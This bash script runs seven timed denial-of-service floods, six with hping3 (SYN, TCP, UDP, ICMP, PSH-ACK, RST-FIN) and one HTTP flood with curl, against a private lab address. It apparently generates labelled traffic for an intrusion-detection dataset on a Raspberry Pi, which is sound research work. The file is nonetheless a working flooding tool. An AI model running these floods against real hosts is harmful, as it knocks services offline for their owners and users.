#!/bin/bash
# =============================================================
# DoS Attack Test - 10 seconds each, 30s break
# =============================================================

TARGET="192.168.1.215"
DURATION=10
BREAK=30

log() {
    echo "[$(date +'%H:%M:%S')] $1 - $2"
}

wait_break() {
    echo "  >> Resting ${BREAK}s..."
    sleep $BREAK
}

echo "========================================"
echo "DoS Test (10s each, 30s break)"
echo "Target: $TARGET"
echo "Start: $(date)"
echo "========================================"

# 1. DoS-SYN_Flood
echo ""; echo "=== [1/7] DoS-SYN_Flood ==="
log "DoS-SYN_Flood" "start"
timeout $DURATION hping3 --flood -S -p 80 $TARGET -q
log "DoS-SYN_Flood" "end"
wait_break

# 2. DoS-TCP_Flood
echo ""; echo "=== [2/7] DoS-TCP_Flood ==="
log "DoS-TCP_Flood" "start"
timeout $DURATION hping3 --flood -p 80 $TARGET -q
log "DoS-TCP_Flood" "end"
wait_break

# 3. DoS-UDP_Flood
echo ""; echo "=== [3/7] DoS-UDP_Flood ==="
log "DoS-UDP_Flood" "start"
timeout $DURATION hping3 --flood --udp -p 5000 $TARGET -q
log "DoS-UDP_Flood" "end"
wait_break

# 4. DoS-ICMP_Flood
echo ""; echo "=== [4/7] DoS-ICMP_Flood ==="
log "DoS-ICMP_Flood" "start"
timeout $DURATION hping3 --flood -1 $TARGET -q
log "DoS-ICMP_Flood" "end"
wait_break

# 5. DoS-PSHACK_Flood
echo ""; echo "=== [5/7] DoS-PSHACK_Flood ==="
log "DoS-PSHACK_Flood" "start"
timeout $DURATION hping3 --flood -PA -p 80 $TARGET -q
log "DoS-PSHACK_Flood" "end"
wait_break

# 6. DoS-RSTFIN_Flood
echo ""; echo "=== [6/7] DoS-RSTFIN_Flood ==="
log "DoS-RSTFIN_Flood" "start"
timeout $DURATION hping3 --flood -RF -p 80 $TARGET -q
log "DoS-RSTFIN_Flood" "end"
wait_break

# 7. DoS-HTTP_Flood
echo ""; echo "=== [7/7] DoS-HTTP_Flood ==="
log "DoS-HTTP_Flood" "start"
END=$((SECONDS + DURATION))
while [ $SECONDS -lt $END ]; do
    curl -s -o /dev/null "http://$TARGET:5000/" &
done
wait
log "DoS-HTTP_Flood" "end"

echo ""
echo "========================================"
echo "Test complete! Check RPi features folder"
echo "for row counts per attack."
echo "End: $(date)"
echo "========================================"
